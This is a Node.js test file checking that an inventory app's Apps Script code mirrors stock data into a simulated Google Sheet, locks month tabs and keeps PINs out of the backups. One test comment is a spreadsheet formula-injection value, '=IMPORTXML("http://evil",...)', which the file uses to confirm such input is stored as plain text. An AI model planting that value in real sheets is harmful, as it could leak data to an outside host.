// "New Inventory Sheet" follows the app: the real google/Mirror.gs, Backup.gs and Bridge.gs against the real server, on made-up stock.
import assert from 'node:assert/strict';
import vm from 'node:vm';
import { readFileSync } from 'node:fs';
import { formatDate } from '../../../shared/gas/engine.js';
import { inventory, made } from './worker.mjs';
const done = m => console.log('ok  ' + m), at = s => Date.parse(s + '+05:30'), app = await inventory(), m = made('2026-12-28', 5), J = JSON.stringify, isDate = v => Object.prototype.toString.call(v) === '[object Date]';
await app.t('tabs', { now: at('2026-12-28T10:00:00') }); await app.start(m.tabs, m.notes); await app.ok(await app.post('/import/finish', { live: true }));
const boss = (await app.api(undefined, 'loginEmployeeSession', 'Pramil', '1111')).pass, entry = (date, sku, qty, comment = '', type = 'In') => app.api(boss, 'processInventoryEntry', { date, type, employee: 'Pramil', items: [{ sku, qty, comment }] }).then(r => assert.equal(r.result.success, true, J(r)));

// ---- a stand-in for the Sheet, with everything that Google does to a value by itself
class Sheet {
  constructor(name) { Object.assign(this, { name, v: [], n: [], b: [], f: [], hidden: false, frozen: [0, 0], rows: 1000, cols: 26, wrote: 0, prot: '' }); }
  getName() { return this.name; } getLastRow() { let n = this.v.length; while (n && (this.v[n - 1] || []).every(x => x === '' || x === undefined)) n--; return n; } getLastColumn() { let w = 0; this.v.forEach(r => (r || []).forEach((x, i) => { if (x !== '' && x !== undefined) w = Math.max(w, i + 1); })); return w; }
  getMaxRows() { return this.rows; } getMaxColumns() { return this.cols; } insertRowsAfter(_, k) { this.rows += k; } insertColumnsAfter(_, k) { this.cols += k; } hideSheet() { this.hidden = true; } setFrozenRows(n) { this.frozen[0] = n; } setFrozenColumns(n) { this.frozen[1] = n; } setColumnWidth() {}
  protect() { const s = this, p = { setDescription(d) { s.prot = d; return p; }, getEditors: () => [], removeEditors() {}, setWarningOnly() {} }; return p; }
  getRange(r, c, h = 1, w = 1) {
    const s = this; assert.ok(r >= 1 && c >= 1 && h >= 1 && w >= 1 && r + h - 1 <= s.rows && c + w - 1 <= s.cols, 'range outside the Sheet');
    const put = (k, g) => { assert.ok(g.length === h && g.every(x => x.length === w), 'size'); g.forEach((x, i) => x.forEach((y, j) => { const row = (s[k][r - 1 + i] = s[k][r - 1 + i] || []); while (row.length < c - 1 + j) row.push(''); row[c - 1 + j] = y; })); return o; }, all = y => Array.from({ length: h }, () => Array(w).fill(y));
    const google = y => { if (y === undefined || y === null || typeof y === 'object' && !isDate(y)) throw new Error('bad cell'); if (typeof y !== 'string') return y; if (y[0] === "'") return y.slice(1); if (y[0] === '=' || y[0] === '+') return '#FORMULA'; if (/^\d+$/.test(y)) return Number(y); if (/^\d\d-[A-Z]{3}$/i.test(y)) throw new Error('a day without a year'); return y; };
    const o = { setValues: g => { s.wrote += h; return put('v', g.map(x => x.map(google))); }, setNotes: g => put('n', g), setNote: x => put('n', all(x)), setBackgrounds: g => put('b', g), setFontColors: g => put('f', g), clearContent: () => put('v', all('')), clearNote: () => put('n', all('')), setFontWeight: () => o, setNumberFormat: () => o, setHorizontalAlignment: () => o }; return o;
  }
}
const book = [], ss = { getSheets: () => book, getSheetByName: n => book.find(s => s.name === n) || null, insertSheet: (n, i) => { const s = new Sheet(n); book.splice(i, 0, s); return s; } }, props = {}, triggers = [], code = ['Mirror', 'Backup', 'Bridge'].map(f => readFileSync(new URL(`../../../google/${f}.gs`, import.meta.url), 'utf8')).join('\n');
/** Apps Script waits for the web, Node cannot: all answers are fetched first and the script starts again from the same Sheet. */
async function script(call, { slow = 0 } = {}) {
  const got = new Map(), keep = { props: { ...props }, book: book.map(s => Object.assign(new Sheet(s.name), structuredClone({ ...s }))) }, asks = [];
  for (;;) {
    let want = null, now = at('2026-12-28T12:00:00'); asks.length = 0; for (const k of Object.keys(props)) delete props[k]; Object.assign(props, keep.props); book.splice(0, book.length, ...keep.book.map(s => Object.assign(new Sheet(s.name), structuredClone({ ...s }))));
    class Clock extends Date { static now() { return now; } }
    const g = { Date: Clock, HELPER: { BRIDGE_SECRET: 'q'.repeat(32), APPS: { inventory: { NAME: 'Inventory', WORKER_URL: 'http://inv.test', BACKUP_SECRET: 'b'.repeat(32), SHEET: 'S'.repeat(44) } } }, Logger: { log() {} }, SpreadsheetApp: { openById: id => { assert.equal(id, 'S'.repeat(44)); return ss; }, flush() {} }, LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock() {} }) }, Utilities: { formatDate: () => '28 Dec, 12:00 PM' }, ContentService: { MimeType: {}, createTextOutput: t => ({ setMimeType: () => t }) },
      ScriptApp: { getProjectTriggers: () => triggers.map(t => ({ getHandlerFunction: () => t })), newTrigger: f => ({ timeBased: () => ({ everyMinutes: n => ({ create: () => { assert.equal(n, 10); if (!want) triggers.push(f); } }) }) }) }, PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] ?? null, setProperty: (k, v) => { assert.ok(v.length < 9000); props[k] = v; }, deleteProperty: k => { delete props[k]; } }) },
      UrlFetchApp: { fetch: (url, o) => { now += slow; asks.push(url.split('/backup/')[1]); if (got.has(url)) return { getContentText: () => got.get(url), getResponseCode: () => 200 }; want = { url, o }; throw new Error('WAIT'); } } };
    vm.createContext(g); const n0 = triggers.length; vm.runInContext(code, g); let out, err = null; try { out = vm.runInContext(call, g); } catch (e) { err = e; }
    if (!want) { if (err) throw err; return { out, asks: [...asks] }; } triggers.length = n0; if (n0 && !keep.t) keep.t = 1;
    got.set(want.url, await (await app.http(want.url.replace('http://inv.test', ''), { headers: want.o.headers })).text());
  }
}
const day = v => (isDate(v) ? formatDate(new Date(v.getTime()), '', 'yyyy-MM-dd HH:mm:ss') : v), sheet = n => ss.getSheetByName(n);
/** Every cell, comment and colour of every tab. */
async function same() {
  const T = await app.tabs(); let cells = 0;
  for (const [n, rows] of Object.entries(T)) {
    if (n === 'Employees') { assert.equal(sheet(n), null); continue; } const s = sheet(n), month = /^[A-Z][a-z]+-\d\d$/.test(n), end = rows.findLastIndex(x => x.r.some(y => y !== '')) + 1; if (!end) continue; assert.ok(s, n); assert.equal(s.getLastRow(), end, n);
    rows.slice(0, end).forEach((x, i) => { for (let c = 0; c < Math.max(x.r.length, s.getLastColumn()); c++) { cells++;
      let a = x.r[c] ?? '', b = (s.v[i] || [])[c] ?? ''; if (a && a.$d) a = a.$d.slice(0, 19).replace('T', ' '); b = day(b);
      if (month && !i && c && a) { assert.ok(isDate(s.v[0][c]), `${n} day ${c}`); a = String(a).slice(0, 6).toUpperCase(); if (/^\d\d-[A-Z]/.test(a)) b = formatDate(new Date(s.v[0][c].getTime()), '', 'dd-MMM').toUpperCase(); else a = x.r[c].$d.slice(0, 19).replace('T', ' '); }
      assert.equal(b, typeof a === 'string' && /^[1-9]\d{0,13}$/.test(a) ? Number(a) : a, `${n} ${i + 1},${c + 1}`); if (!(month && !i && !c)) assert.equal(((s.n[i] || [])[c]) || '', x.n[c] || '', `note ${n} ${i + 1},${c + 1}`);
      if (month && i && c && typeof b === 'number') assert.equal(s.b[i][c], b < 50 ? '#FF0000' : '#FFFFFF'); } });
  } return cells;
}
const BR = J(J({ secret: 'q'.repeat(32), do: 'mirrorOn' })), wrong = J(J({ secret: 'x'.repeat(32), do: 'mirrorOn' }));

assert.deepEqual(JSON.parse((await script(`doPost({ postData: { contents: ${wrong} } })`)).out), { ok: false }); assert.equal(book.length, 0);
// The Sheet as it was left behind: an older December, and PINs in a tab that must not be touched.
{ const s = ss.insertSheet('December-26', 0); s.getRange(1, 1, 1, 3).setValues([['SKU', 1, 2]]); s.getRange(2, 1, 60, 1).setValues(Array.from({ length: 60 }, () => ['old'])); s.getRange(3, 2).setNote('old comment'); }
let r = await script(`doPost({ postData: { contents: ${BR} } })`); assert.deepEqual(JSON.parse(r.out), { ok: true, done: true }); assert.deepEqual(triggers, ['mirrorInventory']); assert.equal(r.asks[1].slice(0, 26), 'cells?tab=December-26&part'); const cells = await same(); assert.match(sheet('December-26').n[0][0], /Last checked: 28 Dec, 12:00 PM/);
done(`the first time: ${cells} cells, comments and colours the same; what was left over is gone; no PINs`);
r = await script(`doPost({ postData: { contents: ${BR} } })`); assert.deepEqual(r.asks, ['parts']); assert.deepEqual(triggers, ['mirrorInventory']); done('nothing changed: one short question, nothing written, no second timer');

book.forEach(s => { s.wrote = 0; }); await entry('2026-12-28', m.skus[2], 7, '=IMPORTXML("http://evil","//a")'); await entry('2026-12-28', m.skus[3], 5, '49060410133501234'); await entry('2026-12-27', m.skus[4], 9, '0042', 'Out');
r = await script('mirrorInventory()'); await same(); assert.deepEqual(r.asks.map(x => x.split('&')[0]).sort(), ['cells?tab=December-26', 'cells?tab=Transactions', 'parts']); assert.ok(sheet('Transactions').v.some(x => x[6] === '=IMPORTXML("http://evil","//a")')); assert.ok(sheet('Transactions').v.some(x => x[6] === '49060410133501234')); done('new entries, also for yesterday: only those two tabs are written; a comment is never a formula');

{ const s = sheet('December-26'); s.v[4][3] = 99999; s.v[90] = ['typed here']; await script('mirrorInventory()'); assert.equal(s.name, 'December-26'); assert.equal(sheet('December-26').v[4][3], 99999); await entry('2026-12-28', m.skus[5], 1); await script('mirrorInventory()'); await same(); sheet('Master_SKU').v[1][0] = 'typed'; delete props.MIRROR_inventory; await script('mirrorInventory()'); await same(); done('what was typed in the Sheet is replaced: with the next entry, or at night at the latest'); }

const go = async s => { await app.t('tabs', { now: at(s) }); await app.t('alarm', {}); };
for (const d of ['2026-12-29', '2026-12-30', '2026-12-31']) await go(d + 'T00:02:05'); await go('2026-12-31T23:45:05'); await script('mirrorInventory()'); await same(); await go('2027-01-01T00:01:05'); await go('2027-01-01T00:02:05'); await entry('2027-01-01', m.skus[1], 60); r = await script('mirrorInventory()'); await same();
{ const s = sheet('January-27'), names = book.map(x => x.name); assert.equal(names.indexOf('January-27'), names.indexOf('December-26') + 1); assert.deepEqual(s.frozen, [1, 1]); assert.equal(s.hidden, false); assert.equal(s.prot, 'January-27 – read-only'); assert.equal(day(s.v[0][1]).slice(0, 10), '2026-12-27'); assert.equal(day(s.v[0].at(-1)).slice(0, 10), '2027-01-01'); assert.match(s.n[0][0], /Last checked/); assert.equal(r.asks[1], 'cells?tab=January-27&part=0'); }
done('1 January: the new month tab is made next to December, locked and coloured');

delete props.MIRROR_inventory; sheet('Master_SKU').v = []; r = await script('mirrorInventory()', { slow: 60000 }); assert.equal(r.out, false); let n = 1; while (!(await script('mirrorInventory()', { slow: 60000 })).out) assert.ok(++n < 12); await same(); done(`time up in between: the next run goes on (${n + 1} runs)`);
assert.equal((await (await app.http('/backup/parts')).json()).error, 'Not allowed.'); { const h = { headers: { 'X-Secret': 'b'.repeat(32) } }; assert.equal((await (await app.http('/backup/cells?tab=Employees&part=0', h)).json()).error, 'Unknown tab.'); assert.ok(!(await (await app.http('/backup/parts', h)).text()).includes('Employees')); } done('only with the secret, and never the PINs');
await app.stop(); process.exit(0);
